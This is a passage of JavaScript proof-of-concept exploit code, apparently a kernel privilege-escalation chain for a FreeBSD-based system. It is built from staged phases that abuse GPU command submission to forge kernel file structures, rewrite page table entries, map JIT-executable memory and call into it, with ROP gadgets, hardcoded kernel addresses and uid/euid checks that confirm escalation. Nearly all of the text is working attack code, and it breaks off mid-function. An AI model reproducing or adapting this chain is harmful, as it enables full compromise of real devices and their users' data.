        calls.push(p1410S(240, [q.sleep50, 0], 'jrSleep'));
        calls.push(p1410S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jrC1Lo'));
        calls.push(p1410S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jrC1Hi'));
        calls.push(p1410S(54, [q.hitFd + 9, 0x4004a101, q.out3], 'jrA80'));
        calls.push(p1410S(54, [q.hitFd + 17, 0x4004a101, q.out4], 'jrA84'));
        calls.push(p1410S(54, [q.hitFd + 18, 0x4004a101, q.out5], 'jrA88'));
        calls.push(p1410S(54, [q.hitFd + 19, 0x4004a101, q.out6], 'jrA82'));
      } else if (q.phase === 'jit_write') {
        try {
          const np = new Uint8Array(q.p24Bytes);
          const lc = q.liveCred;
          p1410PutU64(np, q.slotOffs[20], BigInt.asUintN(64, lc + 0x68n - 0x14n));
          p1410PutU64(np, q.slotOffs[21], BigInt.asUintN(64, lc + 0x82n - 0x14n));
          q.p24Bytes = np;
          write_buffer(q.srcBuf, np);
        } catch (e) {}
        p1410PushSrc(q, calls, q.srcBuf, 'jw');
        calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'jwCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'jwCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'jwSubmit'));
        calls.push(p1410S(240, [q.sleep50, 0], 'jwSleep'));
        const jwC1Lo = q.jitC1Lo >>> 0;
        const jwC1Hi = ((q.jitC1Hi >>> 0) | 0x60000000) >>> 0;
        const jwA82 = ((((q.jitA80 >>> 0) >>> 16) | (((q.jitA84 >>> 0) & 0xffff) << 16)) | 0x80) >>> 0;
        const jwA86 = (((q.jitA84 >>> 0) >>> 16) | (((q.jitA88 >>> 0) & 0xffff) << 16)) >>> 0;
        calls.push(p1410S(123, [q.hitFd + 20, jwC1Lo, jwC1Hi], 'jwW1'));
        calls.push(p1410S(123, [q.hitFd + 21, jwA82, jwA86], 'jwW2'));
        calls.push(p1410S(54, [q.hitFd + 7, 0x4004a101, q.out1], 'jwRbLo'));
        calls.push(p1410S(54, [q.hitFd + 8, 0x4004a101, q.out2], 'jwRbHi'));
        calls.push(p1410S(54, [q.hitFd + 19, 0x4004a101, q.out3], 'jwRbA82'));
      } else if (q.phase === 'kprep') {
      if (!q.kpSrc) {
        try { q.kpSrc = new Uint8Array(read_buffer(q.srcBuf, P1410_SZ)); } catch (e) { q.kpSrc = new Uint8Array(P1410_SZ); }
      }
      if (q.kpStep === 'setup1') {
        calls.push(p1410S(687, [q.sPage + 0x400, 4], 'kpPipe'));
        calls.push(p1410S(97, [28, 2, 17], 'kpSockM'));
        calls.push(p1410S(97, [28, 2, 17], 'kpSockV'));
      } else if (q.kpStep === 'setup2') {
        try {
          const mb = new Uint8Array(24); p1410PutU32(mb, 0, 20); p1410PutU32(mb, 4, 41); p1410PutU32(mb, 8, 61);
          write_buffer(q.sPage + 0x480, mb);
          write_buffer(q.sPage + 0x4c0, new Uint8Array(20));
        } catch (e) {}
        calls.push(p1410S(105, [q.kpMaster, 41, 25, q.sPage + 0x480, 24], 'kpOptM'));
        calls.push(p1410S(105, [q.kpVictim, 41, 46, q.sPage + 0x4c0, 20], 'kpOptV'));
      } else if (q.kpStep === 'diag') {
        calls.push(p1410S(649, [2, 8, q.sPage + 0x500], 'kpVer'));
      } else if (q.kpStep === 'write') {
        const np = new Uint8Array(P1410_SZ); np.set(q.kpSrc, 0);
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[40 + i], BigInt.asUintN(64, q.kpWr[i].addr - 0x14n));
        q.kpSrc = np; write_buffer(q.srcBuf, q.kpSrc);
        p1410PushSrc(q, calls, q.srcBuf, 'kpw');
        calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'kpwCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'kpwCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'kpwSubmit'));
        calls.push(p1410S(240, [q.sleep50, 0], 'kpwSleep'));
        for (let i = 0; i < 4; i++) {
          const v = BigInt.asUintN(64, q.kpWr[i].val);
          const lo = Number(v & 0xffffffffn) >>> 0, hi = Number((v >> 32n) & 0xffffffffn) >>> 0;
          calls.push(p1410S(123, [q.hitFd + 40 + i, lo, hi], 'kpWr' + i));
        }
      } else if (q.kpStep.startsWith('r_')) {
        const np = new Uint8Array(P1410_SZ); np.set(q.kpSrc, 0);
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.kpRd[i] - 0xbcn));
        q.kpSrc = np; write_buffer(q.srcBuf, q.kpSrc);
        p1410PushSrc(q, calls, q.srcBuf, 'kpr');
        calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'kprCmdW'));
        calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'kprCmdR'));
        calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'kprSubmit'));
        calls.push(p1410S(240, [q.sleep50, 0], 'kprSleep'));
        for (let i = 0; i < 4; i++) calls.push(p1410S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'kpRd' + i));
      }
      } else if (q.phase === 'jit_exec') {
      if (q.jxStep === 'create') {
        calls.push(p1410S(533, [0, P1410_JX_SIZE, 7], 'jxCreate'));
      } else if (q.jxStep === 'alias') {
        calls.push(p1410S(534, [q.jxExecFd, 3], 'jxAlias'));
      } else if (q.jxStep === 'map') {
        calls.push(p1410S(480, [q.xferFd, P1410_JX_SIZE], 'jxTrunc'));
        calls.push(p1410S(477, [0, P1410_JX_SIZE, 7, 1, q.jxExecFd, 0], 'jxMapX'));
        calls.push(p1410S(477, [0, P1410_JX_SIZE, 3, 1, q.jxWriteFd, 0], 'jxMapW'));
      } else if (q.jxStep === 'write') {
        const off = q.jxOff;
        const bufs = [q.srcBuf, q.pat, q.pm4, q.pm4P2];
        const lens = [0x4000, 0x4000, 0x2000, 0x2000];
        let pos = off;
        for (let i = 0; i < 4; i++) {
          calls.push(p1410S(478, [q.xferFd, pos, 0], 'jxS' + i));
          calls.push(p1410S(4, [q.xferFd, bufs[i], lens[i]], 'jxW' + i));
          pos += lens[i];
        }
      } else if (q.jxStep === 'final') {
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'jxWSeekAll'));
        calls.push(p1410S(3, [q.xferFd, q.jxRwAddr, P1410_IMG_SIZE], 'jxWRead'));
      } else if (q.jxStep === 'rbcheck') {
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rbS0'));
        calls.push(p1410S(4, [q.xferFd, q.jxRxAddr + 0x121d0, 0x10], 'rbW0'));
        calls.push(p1410S(478, [q.xferFd, 0x10, 0], 'rbS1'));
        calls.push(p1410S(4, [q.xferFd, q.jxRxAddr + 0x12aa0, 0x10], 'rbW1'));
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rbS2'));
        calls.push(p1410S(3, [q.xferFd, q.sPage, 0x20], 'rbR'));
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rbS3'));
        calls.push(p1410S(3, [q.xferFd, q.jxRxAddr + P1410_IMG_SIZE - 8, 8], 'rbXW'));
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rbS4'));
        calls.push(p1410S(4, [q.xferFd, q.jxRxAddr + 0x12a60, 8], 'rbW2'));
        calls.push(p1410S(478, [q.xferFd, 0, 0], 'rbS5'));
        calls.push(p1410S(3, [q.xferFd, q.sPage + 0x20, 8], 'rbR2'));
      } else if (q.jxStep === 'stub') {
        calls.push({ address: q.stubAddr, args: [], tag: 'stubCall' });
      } else if (q.jxStep === 'dlcall') {
        calls.push({ address: q.resKBase + 0x10b50, args: [1, q.sPage + 0x200, q.sPage + 0x148], tag: 'dlCall' });
      } else if (q.jxStep === 'call') {
        calls.push({ address: q.jxEntry, args: [q.entryArg], tag: 'jxCall' });
      }
      }
      calls.push(p1410E());
      q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
      return calls;
    }
    if (q.phase === 'walk') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'd');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'dCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'dCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'dSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'dSleep'));
      for (let i = 0; i < 4; i++) calls.push(p1410S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'dRd' + i));
    } else if (q.phase === 'remap_read') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        p1410PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'ra');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'raCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'raCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'raSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'raSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteTest)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteTest >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, lo, hi], 'raMap'));
      calls.push(p1410S(74, [P1410_COPY, 0x1000, P1410_PROT_R], 'raMp1'));
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'raXSeek'));
      calls.push(p1410S(4, [q.xferFd, P1410_COPY, 0x1000], 'raXW'));
      const olo = Number(BigInt.asUintN(32, q.copyLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.copyLeafVal >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, olo, ohi], 'raRest'));
      calls.push(p1410S(74, [P1410_COPY, 0x1000, P1410_PROT_R | P1410_PROT_W | P1410_PROT_GPU_R | P1410_PROT_GPU_W], 'raMp2'));
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'raYSeek'));
      calls.push(p1410S(3, [q.xferFd, q.sPage, 0x1000], 'raYRd'));
    } else if (q.phase === 'vmid_walk') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.dynAddr + BigInt(i * 4) - 0xbcn));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'vw');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'vwCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'vwCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'vwSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'vwSleep'));
      for (let i = 0; i < 4; i++) calls.push(p1410S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'vwRd' + i));
    } else if (q.phase === 'vmid_patch') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        p1410PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.vmidLeafAddr - 0x14n));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'vp');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'vpCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'vpCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'vpSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'vpSleep'));
      const lo = Number(BigInt.asUintN(32, q.vmidNewLeaf)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.vmidNewLeaf >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, lo, hi], 'vpMap'));
    } else if (q.phase === 'gpu_setpte') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        p1410PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.copyPTEAddr - 0x14n));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'gs');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'gsCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'gsCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'gsSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'gsSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteGpu)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteGpu >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, lo, hi], 'gsMap'));
    } else if (q.phase === 'gpu_copy') {
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'gcXS'));
      calls.push(p1410S(4, [q.xferFd, q.sPage, 0x1000], 'gcXW'));
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'gcXS2'));
      calls.push(p1410S(3, [q.xferFd, P1410_SRC, 0x1000], 'gcXR'));
      calls.push(p1410S(4, [q.sv0, q.pm4GW, 0x1c], 'gcCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'gcCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'gcSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'gcSleep'));
      const olo = Number(BigInt.asUintN(32, q.vmidLeafVal)) >>> 0;
      const ohi = Number(BigInt.asUintN(32, q.vmidLeafVal >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, olo, ohi], 'gcRest'));
      for (let i = 0; i < 8; i++) calls.push(p1410S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'gcRd' + i));
    } else if (q.phase === 'remap_write') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        p1410PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.pteSAddr - 0x14n));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'rwS1'));
      calls.push(p1410S(4, [q.xferFd, q.sPage, 0x1000], 'rwW1'));
      calls.push(p1410S(478, [q.xferFd, 0, 0], 'rwS2'));
      calls.push(p1410S(3, [q.xferFd, P1410_COPY, 0x1000], 'rwR1'));
      p1410PushSrc(q, calls, q.srcBuf, 'rb');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'rbCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'rbCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'rbSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'rbSleep'));
      const lo = Number(BigInt.asUintN(32, q.newPteS)) >>> 0;
      const hi = Number(BigInt.asUintN(32, q.newPteS >> 32n)) >>> 0;
      calls.push(p1410S(123, [q.hitFd + 40, lo, hi], 'rbMap'));
      calls.push(p1410S(477, [P1410_BIG_VA, P1410_BIG_LEN, P1410_PROT_R | P1410_PROT_W, P1410_MAP_PRIVATE | P1410_MAP_ANON | P1410_MAP_FIXED, -1, 0], 'rbMapBig'));
      calls.push(p1410S(3, [q.zeroFd, P1410_BIG_VA, P1410_BIG_LEN], 'rbThrash'));
      for (let i = 0; i < 8; i++) calls.push(p1410S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'rbRd' + i));
    } else if (q.phase === 'thrash_more') {
      calls.push(p1410S(3, [q.zeroFd, P1410_BIG_VA, P1410_BIG_LEN], 'tmThrash'));
      for (let i = 0; i < 8; i++) calls.push(p1410S(54, [q.hitFd + 28 + i, 0x4004a101, q.drOut + i * 4], 'tmRd' + i));
    } else if (q.phase === 'write') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        const rows = [q.dmapAlias - 0x14n, q.dmapAlias + 8n - 0x14n, q.dmapAlias + 0x24n - 0x14n, q.dmapAlias + 0x88n - 0x14n];
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[40 + i], BigInt.asUintN(64, rows[i]));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'w');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'wCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'wCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'wSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'wSleep'));
      for (let i = 0; i < 4; i++) {
        const v = q.flagsNew[i];
        const lo = Number(BigInt.asUintN(32, v)) >>> 0;
        const hi = Number(BigInt.asUintN(32, v >> 32n)) >>> 0;
        calls.push(p1410S(123, [q.hitFd + 40 + i, lo, hi], 'wr' + i));
      }
    } else if (q.phase === 'read_copypte') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        for (let i = 0; i < 4; i++) p1410PutU64(np, q.slotOffs[36 + i], BigInt.asUintN(64, q.copyPTEAddr + BigInt(i * 4) - 0xbcn));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 'cp');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'cpCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'cpCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'cpSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'cpSleep'));
      for (let i = 0; i < 4; i++) calls.push(p1410S(54, [q.hitFd + 36 + i, 0x4004a101, q.drOut + i * 4], 'cpRd' + i));
    } else if (q.phase === 'testwrite') {
      try {
        const np = new Uint8Array(q.p24Bytes);
        p1410PutU64(np, q.slotOffs[40], BigInt.asUintN(64, q.testAlias - 0x14n));
        p1410PutU64(np, q.slotOffs[39], BigInt.asUintN(64, q.testAlias - 0xbcn));
        q.p24Bytes = np;
        write_buffer(q.srcBuf, np);
      } catch (e) {}
      p1410PushSrc(q, calls, q.srcBuf, 't');
      calls.push(p1410S(4, [q.sv0, q.pm4W24, 0x1c], 'tCmdW'));
      calls.push(p1410S(3, [q.sv1, P1410_CMD, 0x1c], 'tCmdR'));
      calls.push(p1410S(54, [q.gcFd, P1410_GC_SUBMIT, q.submitBufW], 'tSubmit'));
      calls.push(p1410S(240, [q.sleep50, 0], 'tSleep'));
      calls.push(p1410S(123, [q.hitFd + 40, 0x11223344, 0x55667788], 'twr'));
      calls.push(p1410S(54, [q.hitFd + 39, 0x4004a101, q.drOut], 'trd'));
    } else if (q.phase === 'probe_fds') {
      for (let i = 0; i < 4; i++) calls.push(p1410S(92, [q.hitFd + 40 + i, 3, 0], 'pfd' + i));
    } else if (q.phase === 'verify' || q.phase === 'restore') {
      calls.push(p1410S(24, [], 'uidR2'));
      calls.push(p1410S(25, [], 'euidR2'));
      calls.push(p1410S(47, [], 'gidR2'));
      calls.push(p1410S(43, [], 'egidR2'));
    } else if (q.phase === 'cleanup') {
      q.cleanupN = 0;
      if (q.closeEnabled && q.cleanupCur <= q.cleanupEnd) {
        const n = Math.min(P1410_CLOSE_PER_ROUND, q.cleanupEnd - q.cleanupCur + 1);
        q.cleanupStartUsed = q.cleanupCur;
        q.cleanupN = n;
        const raw = [];
        for (let i = 0; i < n; i++) raw.push(t.pop_rax, 6, t.pop_rdi, q.cleanupCur + i, t.syscall_wrapper);
        calls.push({ raw, tag: 'closeBatch' });
      }
      if (R === P1410_ROUNDS - 1) {
        const init = [q.gcFd, q.shmFd, q.shm2Fd, q.xferFd, q.sv0, q.sv1, q.zeroFd];
        const seen = {}; let ci = 0;
        for (const fd of init) {
          if (fd >= 0 && !seen[fd] && ci < 20) { calls.push(p1410S(6, [fd], 'ci' + (ci++))); seen[fd] = 1; }
        }
      }
    }
    calls.push(p1410E());
    q.ridx = {}; calls.forEach((c, i) => { if (c.tag) q.ridx[c.tag] = i + 1; });
    return calls;
  }
  return false;
  return [p1410E()];
}

function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const q = p1410;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const rv = (tag) => num(v[q.ridx[tag]]);
  if (R === 0) {
    q.gcFd = rv('open_gc'); q.shmFd = rv('shm'); q.xferFd = rv('xfer'); q.shm2Fd = rv('shm2'); q.zeroFd = rv('open_zero'); q.rtmFd = rv('rtm_socket');
    try { const b = read_memory(q.sv, 8, 'P1410SV'); q.sv0 = p1410U32(b, 0); q.sv1 = p1410U32(b, 4); } catch (e) {}
    const err = p1410ReadErrno(v, q);
    try { q.pid = Number(BigInt.asIntN(64, v[0])); } catch (e) { q.pid = -1; }
    p1410Sync('P1410A', `pid=${q.pid}|gc=${q.gcFd}|shm=${q.shmFd}|xfer=${q.xferFd}|shm2=${q.shm2Fd}|sv=${q.sv0},${q.sv1}|zero=${q.zeroFd}|rtmFd=${q.rtmFd}|err=${err}`);
    if (q.gcFd < 0 || q.shmFd < 0 || q.xferFd < 0 || q.shm2Fd < 0 || q.zeroFd < 0 || q.sv0 < 0 || q.sv1 < 0 || q.rtmFd < 0) q.stop = true;
    return false;
  }
  if (R === 1) {
    if (q.stop) { p1410Sync('P1410B', 'stopped'); return false; }
    let rtmInfo = 'none';
    try {
      const rec = rv('rtm_recv');
      if (rec >= 8) {
        const rb = read_buffer(q.reply, Math.min(rec, 0x400));
        const sl = p1410FindSlide(rb, rec);
        q.slide = sl.slide; q.slideCount = sl.count;
        rtmInfo = `rec=${rec}|slide=0x${sl.slide.toString(16)}|sc=${sl.count}|sig=${sl.samples.join(',')}`;
      } else rtmInfo = `rec=${rec}`;
    } catch (e) { rtmInfo = 'err'; }
    p1410Sync('P1410S', rtmInfo);
    const mmP = rv('mmapP'), mmD = rv('mmapDST'), mmC = rv('mmapCMD'), mmS = rv('mmapSRC');
    const zD = rv('zeroDST'), zC = rv('zeroCMD'), zS = rv('zeroSRC'), ml = rv('mlockP');
    const wc = rv('writeCmdR2'), rc = rv('readCmdR2'), sub = rv('submitR2'), sl = rv('sleepR2');
    q.firstDup = rv('dupFirst');
    let ctl = 0, patN = 0;
    try { const c = p1410Scan(P1410_DST, P1410_PAGES); patN = c.pat; ctl = (c.pat === P1410_VPLEN / 8) ? 1 : 0; } catch (e) {}
    const err = p1410ReadErrno(v, q);
    p1410Sync('P1410B', `mmP=0x${(mmP >>> 0).toString(16)}|mmD=0x${(mmD >>> 0).toString(16)}|mmC=0x${(mmC >>> 0).toString(16)}|mmS=0x${(mmS >>> 0).toString(16)}|zero=${zD},${zC},${zS}|ml=${ml}|wc=${wc}|rc=${rc}|sub=${sub}|slp=${sl}|pat=${patN}|ctl=${ctl}|firstDup=${q.firstDup}|err=${err}`);
    if (mmP !== P1410_P || mmD !== P1410_DST || mmC !== P1410_CMD || mmS !== P1410_SRC || zD !== P1410_DST_LEN || zC !== P1410_SZ || zS !== P1410_SZ || ml !== 0 || wc !== P1410_PAGES * 0x1c || rc !== P1410_PAGES * 0x1c || sub !== 0 || sl !== 0 || !ctl || q.firstDup < 0) q.stop = true;
    if (!q.stop) p1410BuildReadPm4(q.pm4, P1410_P, P1410_DST + P1410_VPLEN);
    return false;
  }
  if (R >= 2 && R <= 7) {
    if (R === 2) {
      const mmP2 = rv('mmapP2'), ml2 = rv('mlockP2'), err = p1410ReadErrno(v, q);
      p1410Sync('P1410C', `mmapP2=0x${(mmP2 >>> 0).toString(16)}|mlockP2=${ml2}|err=${err}`);
      if (mmP2 !== P1410_P2 || ml2 !== 0) q.stop = true;
    }
    return false;
  }
  if (R === 8) {
    if (q.stop) { p1410Sync('P1410D', 'stopped'); return false; }
    q.preEndFd = rv('dupPreEnd');
    const err = p1410ReadErrno(v, q);
    p1410Sync('P1410D', `preEndFd=${q.preEndFd}|err=${err}`);
    return false;
  }
  if (R === 9) {
    if (q.stop) { p1410Sync('P1410D2', 'stopped'); return false; }
    const err = p1410ReadErrno(v, q);
    p1410Sync('P1410D2', `mpc=${rv('mprotectCOW')}|mpg=${rv('mprotectGPUW')}|tr0=${rv('trunc0')}|mpc2=${rv('mprotectCOW2')}|mpg2=${rv('mprotectGPUW2')}|tr2=${rv('trunc2')}|err=${err}`);
    return false;
  }
  if (R >= 10 && R <= 14) return false;
  if (R === 15) {
    if (q.stop) { p1410Sync('P1410E', 'stopped'); return false; }
    q.lastDup = rv('dupEnd');
    const c1 = p1410Scan(P1410_DST + P1410_VPLEN, P1410_PAGES);
    const c2 = p1410Scan(P1410_DST + 2 * P1410_VPLEN, P1410_PAGES);
    const start = q.firstDup, end = q.lastDup, cnt = end - start + 1;
    q.closeEnabled = (start > 0 && end >= start && cnt === P1410_TOTAL_DUPS);
    q.cleanupCur = start; q.cleanupEnd = end;
    const err = p1410ReadErrno(v, q);
    let tails = c1.tails; let useC2 = false;
    if (tails.length === 0 && c2.tails.length > 0) { tails = c2.tails; useC2 = true; }
    q.leakCand = tails.map(t => `${useC2 ? 'c2:' : ''}p${t.pg}:0x${t.val}:z${t.zero}`);
    q.leak = q.leakCand.length > 0 ? q.leakCand[0] : 'none';
    q.wantFake = p1410FgetflExpected(P1410_FAKE_FLAGS);
    q.slotWant = [];
    for (let i = 0; i < P1410_RUNLEN; i++) q.slotWant.push(p1410FgetflExpected((P1410_FAKE_FLAGS & ~0xff00) | ((i & 0xff) << 8)) >>> 0);
    const targets = p1410ScanTargets(c1, 'c1', q).concat(p1410ScanTargets(c2, 'c2', q));
    q.targets = targets.slice(0, 48);
    const candSet = new Set();
    for (const tg of q.targets) for (const fd of tg.cands) candSet.add(fd);
    q.candFds = Array.from(candSet).sort((a, b) => a - b);
    q.exploitReady = false;
    let note = `no-tail-or-target tails=${tails.length} targets=${targets.length}`;
    if (tails.length > 0 && q.targets.length > 0) {
      const tail = tails[0];
      const realFp = BigInt(q.targets[0].fp);
      q.p24FromC2 = useC2;
      const p24pg = tail.pg;
      q.p24pg = p24pg;
      const kBase = tail.big;
      const k24 = BigInt.asUintN(64, kBase + 24n * 0x4000n);
      const fakeOffs = [P1410_FAKE_OFF, P1410_FAKE_OFF2, P1410_FAKE_OFF3, P1410_FAKE_OFF4, P1410_FAKE_OFF5, P1410_FAKE_OFF6, P1410_FAKE_OFF7, P1410_FAKE_OFF8, P1410_FAKE_OFF9, P1410_FAKE_OFF10, P1410_FAKE_OFF11, P1410_FAKE_OFF12, P1410_FAKE_OFF13, P1410_FAKE_OFF14, P1410_FAKE_OFF15, P1410_FAKE_OFF16, P1410_FAKE_OFF17, P1410_FAKE_OFF18, P1410_FAKE_OFF19, P1410_FAKE_OFF20, P1410_FAKE_OFF21, P1410_FAKE_OFF22];
      const extOffs = [0x1900, 0x1a00, 0x1b00, 0x1c00, 0x1d00, 0x1e00, 0x2000, 0x2100, 0x2200, 0x2300, 0x2400, 0x2500, 0x2600, 0x2700, 0x2800, 0x2900, 0x2a00, 0x2b00, 0x2c00, 0x2d00, 0x2e00, 0x2f00];
      const allOffs = fakeOffs.concat(extOffs);
      const STATIC_RDS = [0xffffffff837c9e30n, 0xffffffff837c9e34n, 0xffffffff837c9e38n, 0xffffffff837c9e3cn, 0xffffffff83d89294n, 0xffffffff83d89298n, 0xffffffff81c94064n, 0xffffffff81c94068n, 0xffffffff81c9406cn, 0xffffffff81c94070n, 0xffffffff81c94088n, 0xffffffff81c9408cn, 0xffffffff81c940ecn, 0xffffffff81c940f0n];
      const wrTarget = BigInt.asUintN(64, k24 + BigInt(P1410_WRITE_OFF));
      const fdataA = BigInt.asUintN(64, wrTarget - 0x1cn);
      const fdataB = BigInt.asUintN(64, (realFp + 0x10n) - 0xbcn);
      const fdataC = BigInt.asUintN(64, (realFp + 0x14n) - 0xbcn);
      const fdataD = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataH = BigInt.asUintN(64, realFp + 0x10n);
      const fdataI = BigInt.asUintN(64, (realFp + 0x24n) - 0xbcn);
      const fdataJ = BigInt.asUintN(64, (realFp + 0x28n) - 0xbcn);
      const foChmodAddr = BigInt.asUintN(64, P1410_SHMOPS + q.slide + 0x40n);
      const scratchAddr = BigInt.asUintN(64, k24 + BigInt(P1410_SCRATCH_OFF));
      const fdataR = BigInt.asUintN(64, foChmodAddr - 0x14n);
      const fdataS = BigInt.asUintN(64, foChmodAddr - 0xbcn);
      const fdataT = BigInt.asUintN(64, (foChmodAddr + 4n) - 0xbcn);
      const fdataU = BigInt.asUintN(64, scratchAddr - 4n);
      const fdataV = BigInt.asUintN(64, scratchAddr - 0xbcn);
      const fdataK = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataO = BigInt.asUintN(64, wrTarget - 0xbcn);
      const fdataP = BigInt.asUintN(64, wrTarget - 0xbcn);
